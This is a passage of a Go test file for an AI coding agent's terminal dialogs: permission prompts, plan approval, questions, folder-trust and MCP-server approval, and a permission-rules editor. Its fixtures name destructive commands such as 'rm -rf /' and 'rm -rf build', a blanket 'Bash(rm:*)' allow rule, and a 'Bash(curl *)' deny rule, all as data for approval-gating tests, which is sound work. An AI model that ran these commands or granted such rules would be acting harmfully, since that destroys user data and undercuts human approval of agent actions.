package dialogs

import (
	"encoding/json"
	"strings"
	"testing"
	"time"

	tea "charm.land/bubbletea/v2"
	"github.com/charmbracelet/x/ansi"

	"github.com/sxh-io/sxh/internal/tui/state"
	"github.com/sxh-io/sxh/internal/tui/theme"
)

// richSession loads a session whose pending approval carries the BE-A
// prompt fields.
func richSession(t *testing.T, tool string, args map[string]any, a state.Approval) *state.Session {
	t.Helper()
	raw, _ := json.Marshal(map[string]any{"call_id": "c1", "name": tool, "arguments": args})
	a.ID, a.SessionID, a.TurnID, a.Tool, a.CallID, a.State = "ap-1", "ses-1", "turn-1", tool, "c1", state.ApprovalPending
	if a.ExpiresAt.IsZero() {
		a.ExpiresAt = now.Add(10 * time.Minute)
	}
	s := state.New()
	s.Load(state.Snapshot{
		Session:   state.SessionInfo{ID: "ses-1"},
		Items:     []state.Item{{ID: "it-1", SessionID: "ses-1", TurnID: "turn-1", Type: state.ItemToolCall, Content: raw, Seq: 1}},
		Turns:     []state.Turn{{ID: "turn-1", Status: state.TurnWaitingForApproval}},
		Approvals: []state.Approval{a},
	})
	s.SetConn(state.Conn{State: state.ConnConnected})
	return s
}

func shiftTab() tea.KeyPressMsg { return tea.KeyPressMsg{Code: tea.KeyTab, Mod: tea.ModShift} }

// PERM-03, PERM-09: options come from the daemon (grant_options labels,
// then_modes); shift+tab picks "switch to accept edits" (then_mode).
func TestPermissionGrantOptionsAndThenMode(t *testing.T) {
	args := map[string]any{"path": "calc.py", "old_string": "a", "new_string": "b"}
	s := richSession(t, "Edit", args, state.Approval{ApprovalPrompt: state.ApprovalPrompt{
		Title:        "Edit file",
		ThenModes:    []string{"acceptEdits"},
		GrantOptions: []state.GrantOption{{Scope: "session", Label: "Yes, allow all edits during this session"}},
	}})
	e := env(s, GateGrantScopes)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	got := plain(p.View(e, 120, 40))
	for _, want := range []string{
		"❯ 1. Yes",
		"2. Yes, and switch to accept edits (auto-approve file edits and common file commands) for this session (shift+tab)",
		"3. Yes, allow all edits during this session",
		"4. No",
		"Do you want to make this edit to calc.py?",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in\n%s", want, got)
		}
	}
	msg := act(t, e, p, shiftTab())
	x, ok := msg.(DecideExIntent)
	if !ok || !x.Approve || x.ThenMode != "acceptEdits" || x.SessionID != "" {
		t.Fatalf("shift+tab = %#v, want DecideExIntent{then_mode acceptEdits}", msg)
	}

	// The grant option sends its scope through the plain path.
	p = NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	if d, ok := act(t, e, p, key("3")).(DecideIntent); !ok || !d.Approve || d.Scope != "session" {
		t.Fatalf("option 3 = %#v", d)
	}
	// Without the gate, only Yes / No.
	e = env(s)
	p = NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	if got := plain(p.View(e, 120, 40)); strings.Contains(got, "accept edits") || !strings.Contains(got, "2. No\n") {
		t.Fatalf("ungated options:\n%s", got)
	}
}

// PERM-15: high risk focuses No, warns, and needs a second Enter on Yes.
func TestPermissionHighRiskTwoStep(t *testing.T) {
	s := richSession(t, "Bash", map[string]any{"command": "rm -rf build"}, state.Approval{
		ApprovalPrompt: state.ApprovalPrompt{Risk: state.RiskHigh, Reason: "Deletes files recursively"}})
	e := env(s)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	got := plain(p.View(e, 100, 40))
	if !strings.Contains(got, "❯ 2. No") || !strings.Contains(got, "Deletes files recursively") {
		t.Fatalf("high risk view:\n%s", got)
	}
	if msg := act(t, e, p, key("1")); msg != nil {
		t.Fatalf("first press decided: %#v", msg)
	}
	if !strings.Contains(plain(p.View(e, 100, 40)), "press Enter again to approve") {
		t.Fatal("no second-step notice")
	}
	if d, ok := act(t, e, p, key("enter")).(DecideIntent); !ok || !d.Approve {
		t.Fatalf("second press = %#v", d)
	}
}

// PERM-05: ctrl+e edits the command only with permission_amend; the
// amended input is sent as updated_input (DecideExIntent.Input).
func TestPermissionAmendInputGate(t *testing.T) {
	s := richSession(t, "Bash", map[string]any{"command": "make test"}, state.Approval{})
	e := env(s)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	ctrlE := tea.KeyPressMsg{Code: 'e', Mod: tea.ModCtrl}
	if msg := act(t, e, p, ctrlE); msg != nil {
		t.Fatalf("gate closed: %#v", msg)
	}
	if got := plain(p.View(e, 100, 40)); !strings.Contains(got, "needs daemon permission_amend support") {
		t.Fatalf("no gate notice:\n%s", got)
	}
	e = env(s, GatePermissionAmend)
	p = NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	// Claude Code 2.1.339 shows no ctrl+e hint; the key still works.
	if got := plain(p.View(e, 100, 40)); strings.Contains(got, "ctrl+e to edit") {
		t.Fatalf("ctrl+e hint shown:\n%s", got)
	}
	act(t, e, p, ctrlE)
	for _, r := range " -k" {
		act(t, e, p, key(string(r)))
	}
	// The caret moves: "x" goes in front, the other input fields stay.
	act(t, e, p, tea.KeyPressMsg{Code: tea.KeyHome})
	act(t, e, p, key("x"))
	x, ok := act(t, e, p, key("enter")).(DecideExIntent)
	if !ok || !x.Approve || string(x.Input) != `{"command":"xmake test -k"}` {
		t.Fatalf("amended = %#v", x)
	}
}

// PERM-01: MCP tools show "<server> — <Tool> Tool: (MCP)" and Claude
// Code's About block (captured from 2.1.339); PERM-18: a child's
// request is attributed and Esc denies it without cancelling a turn.
func TestPermissionMCPAndChildAttribution(t *testing.T) {
	s := richSession(t, "mcp__github__create_issue", map[string]any{"title": "Bug"}, state.Approval{})
	e := env(s)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	if got := plain(p.View(e, 100, 40)); !strings.Contains(got, "github — create_issue Tool: (MCP)") || strings.Contains(got, "About the") {
		t.Fatalf("MCP view:\n%s", got)
	}
	// Claude Code 2.1.339: the tool's title names it and the server's
	// description stands in an About block before the question.
	s = richSession(t, "mcp__demo__echo_text", map[string]any{"text": "hi"}, state.Approval{ApprovalPrompt: state.ApprovalPrompt{
		Title: "Tool use",
		About: &state.ToolAbout{Name: "demo — Echo Text", Description: "Echoes the given text back to the caller. Use it to test the connection."},
		GrantOptions: []state.GrantOption{{Scope: "once", Label: "Yes"},
			{Scope: "local", Label: "Yes, and don't ask again for demo — Echo Text commands in /w"}},
	}})
	e = env(s, GateGrantScopes)
	p = NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	want := strings.Join([]string{
		" Tool use",
		" demo — Echo Text Tool: (MCP)",
		strings.Repeat("╌", 100),
		` text: "hi"`,
		strings.Repeat("╌", 100),
		" About the demo — Echo Text Tool:",
		" │ Echoes the given text back to the caller. Use it to test the connection.",
		"",
		" Do you want to proceed?",
		" ❯ 1. Yes",
		"   2. Yes, and don't ask again for demo — Echo Text commands in /w",
		"   3. No",
		"",
		" tab to amend · esc to cancel",
	}, "\n")
	if got := plain(p.View(e, 100, 40)); !strings.HasSuffix(got, want) {
		t.Fatalf("MCP view with About:\n%s\n--- want\n%s", got, want)
	}
	if d, ok := act(t, e, p, key("2")).(DecideIntent); !ok || !d.Approve || d.Scope != "local" {
		t.Fatalf("local answer = %#v", d)
	}

	child := state.Approval{ID: "ap-9", SessionID: "ses-child", TurnID: "t9", Tool: "Bash", State: state.ApprovalPending,
		Resource: "go test ./...", ExpiresAt: now.Add(time.Hour)}
	e = env(state.New())
	e.Session.SetConn(state.Conn{State: state.ConnConnected})
	p = NewPermission(e, &child, PermissionOptions{CanApprove: true, Foreign: &child, Agent: "Explore"})
	got := plain(p.View(e, 100, 40))
	if !strings.Contains(got, "Bash command · from the Explore agent") || !strings.Contains(got, "go test ./...") {
		t.Fatalf("child view:\n%s", got)
	}
	x, ok := act(t, e, p, key("esc")).(DecideExIntent)
	if !ok || x.Approve || x.SessionID != "ses-child" || x.ApprovalID != "ap-9" {
		t.Fatalf("child esc = %#v", x)
	}
}

// PERM-01: a new file shows numbered content between dashed rules, and a
// 60x20 pane keeps the options (capture tui/43).
func TestPermissionCreateFileAndShortLayout(t *testing.T) {
	content := "def mod(a, b):\n    return a % b\n"
	s := richSession(t, "Write", map[string]any{"path": "mod.py", "content": content}, state.Approval{})
	e := env(s)
	p := NewPermission(e, s.PendingApprovals()[0], PermissionOptions{CanApprove: true})
	got := plain(p.View(e, 80, 40))
	for _, want := range []string{" Create file", " mod.py", "  1 def mod(a, b):", "  2     return a % b", "Do you want to create mod.py?"} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in\n%s", want, got)
		}
	}
	lines := p.View(e, 60, 12)
	checkWidth(t, lines, 60)
	if got := plain(lines); !strings.Contains(got, "1. Yes") || !strings.Contains(got, "2. No") {
		t.Fatalf("short pane lost the options:\n%s", got)
	}
}

func interactionSession(t *testing.T, kind string, payload any, role string) *state.Session {
	t.Helper()
	s := state.New()
	s.Load(state.Snapshot{Session: state.SessionInfo{ID: "ses-1"}})
	s.SetConn(state.Conn{State: state.ConnConnected})
	raw, _ := json.Marshal(payload)
	state.SeedInteractions(s, []state.InteractionDTO{{ID: "int-1", SessionID: "ses-1", Kind: kind,
		State: state.InteractionPending, Payload: raw, RequiredRole: role}})
	return s
}

const planText = "# Plan: Add mod() to calc.py\n\n## Approach\n\nAdd `mod(a, b)` under div() with the **same** zero check.\n\n- extend tests\n- run the suite\n"

// PLAN-04, PLAN-03: the plan pane's options, feedback and keys.
func TestPlanPane(t *testing.T) {
	s := interactionSession(t, state.KindPlan, map[string]any{"plan": planText, "plan_path": "/home/dev/.local/state/sxh/plans/ses-1.md"}, "approver")
	e := env(s, GatePlanFiles)
	in := state.InteractionByID(s, "int-1")
	p := NewPlan(e, in, PlanOptions{CanAnswer: true, Home: "/home/dev", Editor: "vim"})
	got := plain(p.View(e, 80, 60))
	for _, want := range []string{
		" Ready to code?", " Here is sxh's plan:", " Plan: Add mod() to calc.py", " Approach",
		" Add mod(a, b) under div() with the same zero check.", " - extend tests",
		"sxh has written up a plan and is ready to execute. Would you like to proceed?",
		"❯ 1. Yes, auto-accept edits", "2. Yes, manually approve edits", "3. Tell sxh what to change",
		"shift+tab to approve with this feedback", "ctrl+g to edit in vim · ~/.local/state/sxh/plans/ses-1.md",
	} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in\n%s", want, got)
		}
	}
	if a, ok := act(t, e, p, key("enter")).(PlanAnswerIntent); !ok || !a.Approved || a.NextMode != "acceptEdits" {
		t.Fatalf("enter = %#v", a)
	}
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	if a, ok := act(t, e, p, key("2")).(PlanAnswerIntent); !ok || !a.Approved || a.NextMode != "default" {
		t.Fatalf("2 = %#v", a)
	}
	// 3: type feedback (digits and j/k type too), Enter sends it.
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	act(t, e, p, key("3"))
	for _, r := range "use 2 tests" {
		act(t, e, p, key(string(r)))
	}
	if got := plain(p.View(e, 80, 60)); !strings.Contains(got, "❯ 3. use 2 tests▏") {
		t.Fatalf("feedback field:\n%s", got)
	}
	if a, ok := act(t, e, p, key("enter")).(PlanAnswerIntent); !ok || a.Approved || a.Feedback != "use 2 tests" {
		t.Fatalf("feedback = %#v", a)
	}
	// Claude Code 2.1.341: words typed while "Yes" is selected become
	// the feedback (the cursor moves to option 3).
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	for _, r := range "hello" {
		act(t, e, p, key(string(r)))
	}
	if got := plain(p.View(e, 80, 60)); !strings.Contains(got, "❯ 3. hello▏") {
		t.Fatalf("typing on Yes:\n%s", got)
	}
	if a, ok := act(t, e, p, key("enter")).(PlanAnswerIntent); !ok || a.Approved || a.Feedback != "hello" {
		t.Fatalf("typed feedback = %#v", a)
	}
	// shift+tab approves with the feedback typed so far.
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	act(t, e, p, key("3"))
	act(t, e, p, key("x"))
	if a, ok := act(t, e, p, shiftTab()).(PlanAnswerIntent); !ok || !a.Approved || a.NextMode != "acceptEdits" || a.Feedback != "x" {
		t.Fatalf("shift+tab = %#v", a)
	}
	// Esc declines; ctrl+g edits.
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	if c, ok := act(t, e, p, key("esc")).(InteractionCancelIntent); !ok || c.Kind != state.KindPlan {
		t.Fatalf("esc = %#v", c)
	}
	p = NewPlan(e, in, PlanOptions{CanAnswer: true})
	if ed, ok := act(t, e, p, tea.KeyPressMsg{Code: 'g', Mod: tea.ModCtrl}).(PlanEditIntent); !ok || ed.InteractionID != "int-1" {
		t.Fatalf("ctrl+g = %#v", ed)
	}
	e2 := env(s)
	p = NewPlan(e2, in, PlanOptions{CanAnswer: true})
	if msg := act(t, e2, p, tea.KeyPressMsg{Code: 'g', Mod: tea.ModCtrl}); msg != nil {
		t.Fatalf("ctrl+g without plan_files = %#v", msg)
	}
	for _, w := range []int{120, 80, 60, 40} {
		checkWidth(t, p.View(e, w, 20), w)
		if got := plain(p.View(e, w, 20)); !strings.Contains(got, "1. Yes") || len(p.View(e, w, 20)) > 20 {
			t.Fatalf("%d cols: options lost or too tall:\n%s", w, got)
		}
	}
}

// PLAN-04, PERM-06: an observer sees the plan inert; the pane closes and
// says who answered when another client decides.
func TestPlanPaneInertAndDecidedElsewhere(t *testing.T) {
	s := interactionSession(t, state.KindPlan, map[string]any{"plan": "do it"}, "approver")
	e := env(s)
	p := NewPlan(e, state.InteractionByID(s, "int-1"), PlanOptions{CanAnswer: false, Role: "observer", ClientID: "me"})
	if got := plain(p.View(e, 80, 40)); !strings.Contains(got, "Waiting for an approver · you are attached as observer") {
		t.Fatalf("inert:\n%s", got)
	}
	if msg := act(t, e, p, key("1")); msg != nil {
		t.Fatalf("observer answered: %#v", msg)
	}
	raw, _ := json.Marshal(map[string]any{"interaction_id": "int-1", "kind": "plan", "state": "ANSWERED",
		"answer": map[string]any{"approved": true}, "answered_by": "laptop"})
	s.Apply(state.Event{Type: "interaction.answered", Payload: raw, Sequence: 5})
	c, ok := p.Sync(e, state.Change{Approvals: true})().(CloseMsg)
	if !ok || c.Toast != "Plan answered by laptop" {
		t.Fatalf("sync = %#v", c)
	}
}

func questionPayload(multi bool, n int) map[string]any {
	qs := []map[string]any{{
		"question": "Should I name the file gamma.txt or delta.txt?", "header": "Filename", "multi_select": multi,
		"options": []map[string]any{
			{"label": "gamma.txt", "description": "Use gamma.txt as the filename."},
			{"label": "delta.txt", "description": "Use delta.txt as the filename."},
		},
	}}
	if n > 1 {
		qs = append(qs, map[string]any{"question": "Which features?", "header": "Features", "multi_select": true,
			"options": []map[string]any{{"label": "auth"}, {"label": "export"}, {"label": "audit"}}})
	}
	return map[string]any{"questions": qs}
}

// PLAN-06: one question, as in capture cc/27.
func TestQuestionPaneSingle(t *testing.T) {
	s := interactionSession(t, state.KindQuestion, questionPayload(false, 1), "controller")
	e := env(s, "questions")
	in := state.InteractionByID(s, "int-1")
	q := NewQuestion(in, QuestionOptions{CanAnswer: true})
	got := plain(q.View(e, 80, 40))
	want := []string{
		// Claude Code 2.1.339's dialog, at a two-column margin.
		"  Ask · Filename\n\n  Should I name the file gamma.txt or delta.txt?\n  ❯ 1. gamma.txt\n       Use gamma.txt as the filename.\n    2. delta.txt",
		"    3. Type something else\n\n  ↑/↓ to navigate · enter to select · esc to cancel",
	}
	if strings.Contains(got, "Chat about this") {
		t.Fatalf("2.1.339 has no chat row:\n%s", got)
	}
	for _, w := range want {
		if !strings.Contains(got, w) {
			t.Fatalf("missing %q in\n%s", w, got)
		}
	}
	a, ok := act(t, e, q, key("2")).(QuestionAnswerIntent)
	if !ok || a.Answers["Should I name the file gamma.txt or delta.txt?"] != "delta.txt" {
		t.Fatalf("2 = %#v", a)
	}
	// Free text.
	q = NewQuestion(in, QuestionOptions{CanAnswer: true})
	act(t, e, q, key("3"))
	for _, r := range "epsilon 1.txt" {
		act(t, e, q, key(string(r)))
	}
	a, ok = act(t, e, q, key("enter")).(QuestionAnswerIntent)
	if o, _ := a.Answers["Should I name the file gamma.txt or delta.txt?"].(map[string]string); !ok || o["other"] != "epsilon 1.txt" {
		t.Fatalf("other = %#v", a)
	}
	// There is no fourth row; Esc declines.
	q = NewQuestion(in, QuestionOptions{CanAnswer: true})
	if m := act(t, e, q, key("4")); m != nil {
		t.Fatalf("4 = %#v", m)
	}
	q = NewQuestion(in, QuestionOptions{CanAnswer: true})
	if c, ok := act(t, e, q, key("esc")).(InteractionCancelIntent); !ok || c.Kind != state.KindQuestion {
		t.Fatalf("esc = %#v", c)
	}
}

// PLAN-07: several questions are tabs with checked chips; multi-select
// toggles with Space; the review tab submits every answer.
func TestQuestionPaneTabsMultiSelectReview(t *testing.T) {
	s := interactionSession(t, state.KindQuestion, questionPayload(false, 2), "controller")
	e := env(s, "questions")
	q := NewQuestion(state.InteractionByID(s, "int-1"), QuestionOptions{CanAnswer: true})
	if got := plain(q.View(e, 80, 40)); !strings.Contains(got, "  Ask  Filename   Features   Submit\n") ||
		!strings.Contains(got, "↑/↓ to navigate · ←/→ to switch · enter to select · esc to cancel") {
		t.Fatalf("tabs:\n%s", got)
	}
	act(t, e, q, key("1")) // answers Filename, moves to Features
	got := plain(q.View(e, 80, 40))
	if !strings.Contains(got, "  Ask  Filename ✔   Features   Submit") || !strings.Contains(got, "Which features?") ||
		!strings.Contains(got, "  ❯ 1. [ ] auth") || !strings.Contains(got, "[ ] Type something else\n       Next\n") ||
		!strings.Contains(got, "↑/↓ to navigate · ←/→ to switch · space to toggle · esc to cancel") {
		t.Fatalf("second tab:\n%s", got)
	}
	act(t, e, q, key("space"))
	act(t, e, q, key("down"))
	act(t, e, q, key("down"))
	act(t, e, q, key("space"))
	if got := plain(q.View(e, 80, 40)); !strings.Contains(got, "[✔] auth") || !strings.Contains(got, "[✔] audit") {
		t.Fatalf("toggles:\n%s", got)
	}
	act(t, e, q, key("tab"))
	got = plain(q.View(e, 80, 40))
	if !strings.Contains(got, "  Filename:  gamma.txt\n  Features:  auth, audit\n\n  ❯ 1. Submit answers\n    2. Cancel\n") {
		t.Fatalf("review:\n%s", got)
	}
	a, ok := act(t, e, q, key("enter")).(QuestionAnswerIntent)
	if !ok || a.Answers["Should I name the file gamma.txt or delta.txt?"] != "gamma.txt" ||
		strings.Join(a.Answers["Which features?"].([]string), ",") != "auth,audit" {
		t.Fatalf("submit = %#v", a)
	}
	for _, w := range []int{120, 80, 60, 40} {
		checkWidth(t, q.View(e, w, 12), w)
	}
}

// LAUNCH-05, LAUNCH-06, Claude Code 2.1.353 (live, captures
// cc-2.1.353/trust/trust-hooks-2.1.353-120): the trust dialog names the
// folder and nothing of what its settings hold; "No, exit" has the
// focus and the answers carry no numbers.
func TestTrustDialog(t *testing.T) {
	info := TrustInfo{Path: "/home/dev/src/calc", Required: true, Loads: []TrustLoad{
		{Kind: "permissions", Path: "/home/dev/src/calc/.sxh/settings.json", Detail: "2 rules"},
		{Kind: "hooks", Path: "/home/dev/src/calc/.sxh/settings.json"},
		{Kind: "mcp", Path: "/home/dev/src/calc/.mcp.json", Detail: "github"},
	}, Disclosures: &TrustDisclosures{
		AllowRules:            TrustGrants{Count: 2, Items: []string{"Bash(rm:*)", "Read"}, Sources: []string{".sxh/settings.json"}},
		AdditionalDirectories: TrustGrants{Count: 1, Items: []string{"../other"}, Sources: []string{".sxh/settings.json"}},
		HookSources:           []string{".sxh/settings.json"},
		SettingsFiles:         []string{".sxh/settings.json"},
	}}
	d := NewTrust(info, "/home/dev")
	e := env(nil)
	got := plain(d.View(e, 120, 40))
	want := strings.Repeat("─", 120) + "\n Trust this folder?\n\n /home/dev/src/calc\n\n Files here can run code without asking. Learn more: https://code.claude.com/docs/en/permissions\n\n ❯ No, exit\n   Yes, I trust this folder\n\n enter to confirm · esc to cancel"
	if got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
	// The rule and the bold title in the warning colour, the path bold.
	raw := strings.Join(d.View(e, 120, 40), "\n")
	th := e.Theme
	if !strings.Contains(raw, th.Render(theme.Warning, strings.Repeat("─", 120))) ||
		!strings.Contains(raw, th.Spec(theme.Warning).Merge(theme.Spec{Bold: true}).Render("Trust this folder?")) ||
		!strings.Contains(raw, TitleSpec.Render("/home/dev/src/calc")) {
		t.Fatalf("styles:\n%q", raw)
	}
	if m, ok := act(t, e, d, key("enter")).(TrustDecisionMsg); !ok || m.Trusted {
		t.Fatalf("enter = %#v", m)
	}
	// No numbers are shown, so a digit decides nothing.
	d = NewTrust(info, "/home/dev")
	if handled, cmd := d.HandleAction(e, "", "2"); !handled || cmd != nil {
		t.Fatalf("digit: handled=%v cmd=%v", handled, cmd != nil)
	}
	act(t, e, d, key("down"))
	if m, ok := act(t, e, d, key("enter")).(TrustDecisionMsg); !ok || !m.Trusted || m.Path != "/home/dev/src/calc" {
		t.Fatalf("down, enter = %#v", m)
	}
}

// LAUNCH-08: project MCP server approval (capture cc/02).
func TestMCPApprovalDialog(t *testing.T) {
	s := state.New()
	s.Load(state.Snapshot{Session: state.SessionInfo{ID: "ses-1"}})
	raw, _ := json.Marshal(map[string]any{"server": "github", "summary": "npx -y @modelcontextprotocol/server-github", "transport": "stdio"})
	s.Apply(state.Event{Type: "mcp.server_approval_required", Payload: raw, Sequence: 1})
	reqs := state.PendingMCP(s)
	if len(reqs) != 1 {
		t.Fatalf("pending = %#v", reqs)
	}
	e := env(s)
	d := NewMCPApproval(reqs[0], true, "approver")
	got := plain(d.View(e, 80, 30))
	// Claude Code 2.1.341 (live, cc-trust-mcp-yes, -digit): no command
	// line, the docs sentence, no numbers; a digit does nothing.
	want := "  New MCP server found in this project: github\n\n" +
		"  MCP servers may execute code or access system resources. All tool calls\n  require approval. Learn more in the MCP documentation.\n\n" +
		"    Use this MCP server\n    Use this and all future MCP servers in this project\n  ❯ Continue without using this MCP server\n\n  enter to confirm · esc to reject"
	if !strings.Contains(got, want) || strings.Contains(got, "npx") {
		t.Fatalf("want\n%s\nin\n%s", want, got)
	}
	if handled, cmd := d.HandleAction(e, "", "2"); !handled || cmd != nil {
		t.Fatalf("digit: handled=%v cmd=%v", handled, cmd != nil)
	}
	act(t, e, d, key("up"))
	if m, ok := act(t, e, d, key("enter")).(MCPDecisionIntent); !ok || !m.Approved || !m.All || m.Server != "github" {
		t.Fatalf("up, enter = %#v", m)
	}
	if !strings.Contains(strings.Join(NewMCPApproval(reqs[0], true, "approver").View(Env{Theme: e.Theme, Glyphs: e.Glyphs, Hyperlinks: true}, 80, 30), "\n"), "https://code.claude.com/docs/en/mcp") {
		t.Fatal("no docs link")
	}
	d = NewMCPApproval(reqs[0], true, "approver")
	if m, ok := act(t, e, d, key("enter")).(MCPDecisionIntent); !ok || m.Approved {
		t.Fatalf("enter = %#v", m)
	}
	raw, _ = json.Marshal(map[string]any{"server": "github", "approved": true})
	s.Apply(state.Event{Type: "mcp.server_approval_decided", Payload: raw, Sequence: 2})
	if c, ok := d.Sync(e, state.Change{Approvals: true})().(CloseMsg); !ok || c.ID != "mcp-approval:github" {
		t.Fatalf("sync = %#v", c)
	}
}

// PLAN-08: the checklist glyphs, strikethrough and the 5-item window.
func TestTodoBlock(t *testing.T) {
	e := env(nil)
	l := state.TodoList{Todos: []state.Todo{
		{ID: "1", Content: "Read calc.py and the tests", Status: state.TodoCompleted},
		{ID: "2", Content: "Add mod() under div()", Status: state.TodoInProgress},
		{ID: "3", Content: "Run the suite with coverage", Status: state.TodoPending},
	}}
	got := plain(TodoBlock(e.Theme, e.Glyphs, l, 80, true))
	want := "  ⎿ \u00a0✔ Read calc.py and the tests\n     ◼ Add mod() under div()\n     ◻ Run the suite with coverage"
	if got != want {
		t.Fatalf("under spinner:\n%s\nwant\n%s", got, want)
	}
	if got := plain(TodoBlock(e.Theme, e.Glyphs, l, 80, false)); !strings.HasPrefix(got, "  1/3 tasks done\n  ✔ Read") {
		t.Fatalf("idle:\n%s", got)
	}
	if ansiOut := strings.Join(TodoBlock(e.Theme, e.Glyphs, l, 80, true), "\n"); !strings.Contains(ansiOut, "\x1b[9;") && !strings.Contains(ansiOut, ";9m") && !strings.Contains(ansiOut, "\x1b[9m") {
		t.Fatalf("done item not struck through: %q", ansiOut)
	}
	var many []state.Todo
	for i := 0; i < 9; i++ {
		st := state.TodoCompleted
		if i == 6 {
			st = state.TodoInProgress
		} else if i > 6 {
			st = state.TodoPending
		}
		many = append(many, state.Todo{ID: string(rune('a' + i)), Content: "task " + string(rune('a'+i)), Status: st})
	}
	lines := TodoBlock(e.Theme, e.Glyphs, state.TodoList{Todos: many}, 40, true)
	got = plain(lines)
	if !strings.Contains(got, "◼ task g") || !strings.Contains(got, "… +4 more") || len(lines) != 6 {
		t.Fatalf("window:\n%s", got)
	}
	checkWidth(t, TodoBlock(e.Theme, e.Glyphs, l, 20, true), 20)
}

func rulesList() RulesList {
	return RulesList{Mode: "acceptEdits", Rules: []Rule{
		{ID: "r1", Source: "config", ToolPattern: "Read", Effect: "allow"},
		{ID: "r2", Source: "workspace", ToolPattern: "Bash", ResourcePattern: "npm test *", Effect: "allow", Removable: true},
		{ID: "r3", Source: "session", ToolPattern: "Bash", ResourcePattern: "git push *", Effect: "ask", Removable: true},
		{ID: "r4", Source: "config", ToolPattern: "Bash", ResourcePattern: "rm -rf /", Effect: "deny"},
	}}
}

// PERM-13, CMD-09: /permissions tabs, search, add and remove.
func TestPermissionsDialog(t *testing.T) {
	s := state.New()
	s.Load(state.Snapshot{Session: state.SessionInfo{ID: "ses-1"}})
	e := env(s, "permission_rules")
	d := NewPermissions(PermissionsOptions{CanEdit: true, Workspace: "/home/dev/src/calc"})
	if got := plain(d.View(e, 80, 30)); !strings.Contains(got, "Loading rules…") {
		t.Fatalf("loading:\n%s", got)
	}
	d.SetRules(rulesList(), 0)
	got := plain(d.View(e, 80, 30))
	for _, want := range []string{"Permissions  Recently blocked   Allow   Ask   Deny   Workspace", "Allow", "Ask", "Deny", "Workspace", "Recently blocked",
		"sxh won't ask before using allowed tools.", "⌕ type to search", "❯ Add a new rule…",
		"Read · config", "Bash(npm test *) · workspace"} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in\n%s", want, got)
		}
	}
	if strings.Contains(got, "git push") {
		t.Fatalf("ask rule on the Allow tab:\n%s", got)
	}
	// Search.
	act(t, e, d, key("/"))
	for _, r := range "npm" {
		act(t, e, d, key(string(r)))
	}
	if got := plain(d.View(e, 80, 30)); strings.Contains(got, "Read") || !strings.Contains(got, "npm test") {
		t.Fatalf("search:\n%s", got)
	}
	act(t, e, d, key("esc"))
	// Remove: Enter on a removable rule asks (Claude Code's "Delete
	// allow rule?"), Yes, delete confirms. The header has the focus
	// first: ↓ moves it to the list.
	act(t, e, d, key("down"))
	act(t, e, d, key("down"))
	act(t, e, d, key("down"))
	act(t, e, d, key("enter"))
	if got := plain(d.View(e, 80, 30)); !strings.Contains(got, "Delete allow rule?") || !strings.Contains(got, "Bash(npm test *)") ||
		!strings.Contains(got, "sxh stops applying this rule.") || !strings.Contains(got, "❯ 1. Yes, delete") || !strings.Contains(got, "2. No") {
		t.Fatalf("confirm:\n%s", got)
	}
	if r, ok := act(t, e, d, key("enter")).(RuleRemoveIntent); !ok || r.RuleID != "r2" || r.Effect != "allow" || r.Rule != "Bash(npm test *)" || r.Scope != "" {
		t.Fatalf("remove = %#v", r)
	}
	// A settings rule is removed from its file.
	l := rulesList()
	l.Rules = append(l.Rules, Rule{ID: "s1", Source: "settings", Rule: "WebFetch", ToolPattern: "WebFetch", Scope: "project", Effect: "allow"})
	d.SetRules(l, 0)
	d.cursor = 3
	act(t, e, d, key("enter"))
	act(t, e, d, key("down"))
	if c := act(t, e, d, key("enter")); c != nil {
		t.Fatalf("No: %#v", c)
	}
	d.cursor = 3
	act(t, e, d, key("enter"))
	if r, ok := act(t, e, d, key("enter")).(RuleRemoveIntent); !ok || r.Scope != "project" || r.Rule != "WebFetch" {
		t.Fatalf("settings remove = %#v", r)
	}
	// A config rule cannot be removed.
	d.SetRules(rulesList(), 0)
	d.cursor = 1
	act(t, e, d, key("enter"))
	if got := plain(d.View(e, 80, 30)); !strings.Contains(got, "cannot be removed here") {
		t.Fatalf("config rule:\n%s", got)
	}
	// Add on the Deny tab.
	act(t, e, d, tea.KeyPressMsg{Code: tea.KeyRight})
	act(t, e, d, tea.KeyPressMsg{Code: tea.KeyRight})
	// The focus stayed in the list across the tabs (Claude Code
	// 2.1.358, OWN-122).
	if d.header || d.cursor != 0 {
		t.Fatalf("header %v cursor %d after the tab switch", d.header, d.cursor)
	}
	act(t, e, d, key("enter"))
	if got := plain(d.View(e, 80, 30)); !strings.Contains(got, "Add deny permission rule") || !strings.Contains(got, "e.g., WebFetch or Bash(ls:*)") {
		t.Fatalf("add:\n%s", got)
	}
	for _, r := range "Bash(curl *)" {
		act(t, e, d, key(string(r)))
	}
	act(t, e, d, key("enter"))
	got = plain(d.View(e, 80, 30))
	for _, want := range []string{"Where should this rule be saved?", "❯ 1. Project settings (local)", "Saved in .sxh/settings.local.json",
		"2. Project settings", "Checked in at .sxh/settings.json", "3. User settings", "Saved in ~/.sxh/settings.json"} {
		if !strings.Contains(got, want) {
			t.Fatalf("missing %q in\n%s", want, got)
		}
	}
	act(t, e, d, key("down"))
	a, ok := act(t, e, d, key("enter")).(RuleAddIntent)
	if !ok || a.Effect != "deny" || a.ToolPattern != "Bash" || a.ResourcePattern != "curl *" || a.Scope != "project" || a.Rule != "Bash(curl *)" {
		t.Fatalf("add = %#v", a)
	}
	// Observers cannot edit; the blocked tab shows its gate.
	d = NewPermissions(PermissionsOptions{CanEdit: false, Role: "observer"})
